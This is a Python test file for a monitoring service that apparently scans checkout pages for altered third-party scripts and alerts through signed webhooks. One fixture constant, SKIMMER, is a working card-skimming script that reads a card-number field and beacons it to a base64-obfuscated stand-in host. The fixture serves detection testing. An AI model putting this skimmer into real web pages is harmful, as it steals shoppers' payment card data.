from __future__ import annotations

import asyncio
import json
import uuid
from collections.abc import AsyncIterator
from contextlib import asynccontextmanager
from datetime import UTC, datetime, timedelta

import pytest
from prometheus_client import REGISTRY
from sqlalchemy import func, select
from sqlalchemy.ext.asyncio import AsyncEngine, AsyncSession, async_sessionmaker

from script_sentinel import schedule, sites, webhooks
from script_sentinel.config import Settings
from script_sentinel.db import make_engine, make_sessionmaker
from script_sentinel.db.models import (
    DeliveryStatus,
    EventKind,
    OutboxEvent,
    Scan,
    ScanSchedule,
    ScanStatus,
    ScanTrigger,
    Severity,
    WebhookDelivery,
)
from script_sentinel.fetch import PageFetcher
from script_sentinel.webhooks import DeliveryPolicy, Dispatcher, HttpSender
from script_sentinel.worker import Worker, build_worker
from tests.conftest import FixtureSite
from tests.test_webhooks import SECRET, Clock, FakeSender, receiver_mod

T0 = datetime(2026, 11, 30, 9, 0, tzinfo=UTC)
VENDOR_V1 = "window.widget = function () { return 1; };\n"
SKIMMER = (
    VENDOR_V1
    + 'document.addEventListener("change", function (e) {\n'
    + '  navigator.sendBeacon("https://" + atob("Y29sbGVjdC5za2ltLnRlc3Q=") + "/b",\n'
    + '    document.querySelector("#cardnumber").value);\n});\n'
)


@pytest.fixture
async def engine(database_url: str) -> AsyncIterator[AsyncEngine]:
    engine = make_engine(database_url)
    try:
        yield engine
    finally:
        await engine.dispose()


def _worker(
    engine: AsyncEngine,
    clock: Clock,
    sender: webhooks.Sender,
    *,
    retry: schedule.RetryPolicy | None = None,
) -> Worker:
    maker = make_sessionmaker(engine)
    return Worker(
        maker,
        locks=schedule.locks_for(engine),
        fetcher_factory=PageFetcher,
        dispatcher=Dispatcher(maker, sender, policy=DeliveryPolicy(jitter=0), clock=clock),
        retry=retry or schedule.RetryPolicy(base_seconds=60, alert_after=2, jitter=0),
        clock=clock,
        rng=lambda: 0.5,
    )


async def _register(
    maker: async_sessionmaker[AsyncSession], site: FixtureSite, hook_url: str | None = None
) -> None:
    async with maker() as session, session.begin():
        await sites.create_site(
            session, name="shop", allowed_origins=[site.origin], scan_interval_hours=24
        )
        await sites.add_page(session, "shop", url=site.url("/checkout"), payment_page=True)
        if hook_url is not None:
            await webhooks.create_webhook(
                session, name="ops", url=hook_url, min_severity=Severity.LOW, secret=SECRET
            )


async def test_a_compromised_vendor_reaches_the_webhook(
    engine: AsyncEngine, fixture_site: FixtureSite, cdn: FixtureSite
) -> None:
    cdn.set("/widget.js", VENDOR_V1, content_type="text/javascript")
    fixture_site.page("/checkout", f'<html><script src="{cdn.url("/widget.js")}"></script></html>')
    maker = make_sessionmaker(engine)
    receiver = receiver_mod.Receiver(SECRET)
    with receiver_mod.start(receiver) as hook_url:
        await _register(maker, fixture_site, hook_url)
        # Real time: the receiver checks the signature's timestamp against its own clock.
        start = datetime.now(UTC)
        clock = Clock(start)
        sender = HttpSender(timeout_seconds=5)
        worker = _worker(engine, clock, sender)
        try:
            # First tick: the baseline scan, nothing to report.
            stats = await worker.tick()
            (run,) = stats.scans
            assert (run.site, run.outcome, run.status, run.findings) == (
                "shop",
                "scanned",
                ScanStatus.COMPLETED,
                0,
            )
            assert stats.deliveries.claimed == 0
            # Nothing is due until the interval has passed.
            clock.advance(hours=23)
            assert (await worker.tick()).scans == []

            # The vendor ships a skimmer; the next scheduled scan catches it.
            cdn.set("/widget.js", SKIMMER, content_type="text/javascript")
            clock.advance(hours=1)
            stats = await worker.tick()
            (run,) = stats.scans
            assert (run.outcome, run.findings) == ("scanned", 1)
            assert stats.deliveries.delivered == 1
        finally:
            await sender.aclose()

    (got,) = receiver.received
    assert got["verified"]
    payload = got["payload"]
    assert payload["type"] == "findings.raised"
    assert payload["site"] == "shop"
    assert payload["severity"] in ("high", "critical")
    (finding,) = payload["data"]["findings"]
    assert finding["kind"] == "script.changed"
    assert finding["locator"] == cdn.url("/widget.js")
    assert payload["data"]["trigger"] == "schedule"
    async with maker() as session:
        view = await schedule.get_schedule(session, "shop", now=clock.now)
        assert view.next_run_at == start + timedelta(hours=48)
        triggers = list(await session.scalars(select(Scan.trigger)))
        assert triggers == [ScanTrigger.SCHEDULE, ScanTrigger.SCHEDULE]


async def test_failing_scans_back_off_alert_and_recover(
    engine: AsyncEngine, fixture_site: FixtureSite
) -> None:
    maker = make_sessionmaker(engine)
    fixture_site.set("/checkout", "down", status=503)
    await _register(maker, fixture_site, "https://ops.test/hook")
    clock = Clock(T0)
    sender = FakeSender()
    worker = _worker(engine, clock, sender)

    (run,) = (await worker.tick()).scans
    assert (run.outcome, run.status) == ("failed", ScanStatus.FAILED)
    assert (
        run.error
        == f"no page could be inventoried: {fixture_site.url('/checkout')}: http_error 503"
    )
    async with maker() as session:
        row = (await session.scalars(select(ScanSchedule))).one()
        assert (row.consecutive_failures, row.next_run_at) == (1, T0 + timedelta(seconds=60))
        assert row.last_scan_id == run.scan_id  # the failed scan is kept as evidence
        assert row.last_success_at is None

    clock.advance(seconds=59)
    assert (await worker.tick()).scans == []
    clock.advance(seconds=1)
    stats = await worker.tick()
    assert [r.outcome for r in stats.scans] == ["failed"]
    assert stats.deliveries.delivered == 1
    (_, body, _) = sender.sent[0]
    alert = json.loads(body)
    assert alert["type"] == "scan.failed"
    assert alert["data"]["failures"] == 2
    assert "http_error 503" in alert["data"]["error"]

    # A third failure doesn't alert again.
    clock.advance(seconds=120)
    stats = await worker.tick()
    assert stats.deliveries.claimed == 0

    # Back up: the scan that ends the streak says so.
    fixture_site.page("/checkout", "<html><script>ok()</script></html>")
    clock.advance(seconds=240)
    stats = await worker.tick()
    assert [r.outcome for r in stats.scans] == ["scanned"]
    assert json.loads(sender.sent[-1][1])["type"] == "scan.recovered"
    async with maker() as session:
        kinds = list(
            await session.scalars(select(OutboxEvent.kind).order_by(OutboxEvent.created_at))
        )
        assert kinds == [EventKind.SCAN_FAILED, EventKind.SCAN_RECOVERED]
        row = (await session.scalars(select(ScanSchedule))).one()
        assert row.consecutive_failures == 0
        assert row.next_run_at == clock.now + timedelta(hours=24)


async def test_an_error_rolls_the_scan_back_and_counts_as_a_failure(
    engine: AsyncEngine, fixture_site: FixtureSite
) -> None:
    maker = make_sessionmaker(engine)
    fixture_site.page("/checkout", "<html></html>")
    await _register(maker, fixture_site)

    @asynccontextmanager
    async def broken() -> AsyncIterator[PageFetcher]:
        raise RuntimeError("no network today")
        yield PageFetcher()  # pragma: no cover

    clock = Clock(T0)
    worker = _worker(engine, clock, FakeSender())
    worker._fetcher_factory = broken
    (run,) = (await worker.tick()).scans
    assert (run.outcome, run.error) == ("error", "RuntimeError: no network today")
    async with maker() as session:
        assert await session.scalar(select(func.count()).select_from(Scan)) == 0
        row = (await session.scalars(select(ScanSchedule))).one()
        assert (row.consecutive_failures, row.last_error) == (1, "RuntimeError: no network today")


async def test_locked_removed_and_no_longer_due_sites_are_skipped(
    engine: AsyncEngine, fixture_site: FixtureSite
) -> None:
    maker = make_sessionmaker(engine)
    fixture_site.page("/checkout", "<html></html>")
    await _register(maker, fixture_site)
    clock = Clock(T0)
    worker = _worker(engine, clock, FakeSender())
    ((site_id, name),) = await worker.due()

    # Another worker holds the site.
    async with worker._locks.hold(site_id):
        assert (await worker.scan_one(site_id, name)).outcome == "locked"
    # Scanned meanwhile by someone else: no longer due once the lock is ours.
    async with maker() as session, session.begin():
        await schedule.run_now(session, "shop", clock=lambda: T0 + timedelta(hours=1))
    assert (await worker.scan_one(site_id, name)).outcome == "skipped"
    # Its last page removed between listing and scanning.
    clock.advance(hours=2)
    async with maker() as session, session.begin():
        await sites.remove_page(session, "shop", fixture_site.url("/checkout"))
    assert (await worker.scan_one(site_id, name)).outcome == "skipped"
    # Renamed or removed: the name no longer resolves.
    run = await worker.scan_one(uuid.uuid4(), "gone")
    assert run.outcome == "skipped"
    assert await worker._record_error(uuid.uuid4(), "gone", "x") == type(run)(
        "gone", "skipped", error="the site was removed"
    )


async def test_scan_one_skips_a_site_deleted_mid_scan(
    engine: AsyncEngine, fixture_site: FixtureSite
) -> None:
    maker = make_sessionmaker(engine)
    fixture_site.page("/checkout", "<html></html>")
    await _register(maker, fixture_site)
    worker = _worker(engine, Clock(T0), FakeSender())
    ((site_id, _),) = await worker.due()
    # The name resolves to nothing while the id still matches: a SiteError, skipped.
    run = await worker.scan_one(site_id, "renamed")
    assert (run.outcome, run.error) == ("skipped", "site 'renamed' not found")


async def test_run_loops_until_stopped_and_survives_a_bad_tick(engine: AsyncEngine) -> None:
    worker = _worker(engine, Clock(T0), FakeSender())
    stop = asyncio.Event()
    calls = 0
    real_tick = worker.tick

    async def flaky() -> object:
        nonlocal calls
        calls += 1
        if calls == 1:
            raise ConnectionError("database restarting")
        return await real_tick()

    worker.tick = flaky  # type: ignore[method-assign,assignment]
    ticks: list[object] = []

    def on_tick(stats: object) -> None:
        ticks.append(stats)
        if len(ticks) == 2:
            stop.set()

    def ticked(outcome: str) -> float:
        value = REGISTRY.get_sample_value("sentinel_worker_ticks_total", {"outcome": outcome})
        return value or 0.0

    ok, errors = ticked("ok"), ticked("error")
    assert await worker.run(stop=stop, poll_seconds=0.01, on_tick=on_tick) == 2
    assert calls == 3
    assert (ticked("ok") - ok, ticked("error") - errors) == (2, 1)
    # Without a callback it still ticks.
    stop2 = asyncio.Event()
    asyncio.get_running_loop().call_later(0.05, stop2.set)
    assert await worker.run(stop=stop2, poll_seconds=0.01) >= 1


async def test_build_worker(sqlite_url: str) -> None:
    engine = make_engine(sqlite_url)
    try:
        settings = Settings(
            database_url=sqlite_url,
            worker_scan_concurrency=3,
            scan_failure_alert_after=4,
            webhook_max_attempts=2,
        )
        worker = build_worker(settings, engine)
        assert isinstance(worker._locks, schedule.LocalLocks)
        assert worker.retry.alert_after == 4
        assert worker.dispatcher.policy.max_attempts == 2
        assert isinstance(worker.dispatcher.sender, HttpSender)
        assert worker.owns_sender
        stats = await worker.tick()
        assert stats.to_dict() == {
            "scans": [],
            "deliveries": {
                "claimed": 0,
                "delivered": 0,
                "retrying": 0,
                "failed": 0,
                "errors": [],
            },
        }
        await worker.aclose()
        fake = FakeSender()
        borrowed = build_worker(settings, engine, sender=fake)
        assert borrowed.dispatcher.sender is fake
        assert not borrowed.owns_sender
        await borrowed.aclose()  # leaves a sender it doesn't own alone
    finally:
        await engine.dispose()


def test_settings_validate_retry_bounds() -> None:
    with pytest.raises(ValueError, match="scan_retry_max_seconds"):
        Settings(scan_retry_base_seconds=600, scan_retry_max_seconds=60)
    with pytest.raises(ValueError, match="webhook_retry_max_seconds"):
        Settings(webhook_retry_base_seconds=600, webhook_retry_max_seconds=60)


async def test_deliveries_listed_after_a_tick(
    engine: AsyncEngine, fixture_site: FixtureSite
) -> None:
    maker = make_sessionmaker(engine)
    fixture_site.set("/checkout", "down", status=500)
    await _register(maker, fixture_site, "https://ops.test/hook")
    clock = Clock(T0)
    worker = _worker(
        engine,
        clock,
        FakeSender(webhooks.SendResult(status_code=500, error="HTTP 500")),
        retry=schedule.RetryPolicy(alert_after=1, jitter=0),
    )
    stats = await worker.tick()
    assert stats.deliveries.retrying == 1
    async with maker() as session:
        (delivery,) = await webhooks.list_deliveries(session, "ops")
        assert delivery.status is DeliveryStatus.PENDING
        assert delivery.last_status_code == 500
        assert await session.scalar(select(func.count()).select_from(WebhookDelivery)) == 1


async def test_a_tick_with_a_stale_site_skips_it(engine: AsyncEngine) -> None:
    worker = _worker(engine, Clock(T0), FakeSender())

    async def stale() -> list[tuple[uuid.UUID, str]]:
        return [(uuid.uuid4(), "gone")]

    worker.due = stale  # type: ignore[method-assign]
    stats = await worker.tick()
    assert [run.to_dict() for run in stats.scans] == [
        {
            "site": "gone",
            "outcome": "skipped",
            "scan_id": None,
            "status": None,
            "findings": 0,
            "error": None,
        }
    ]
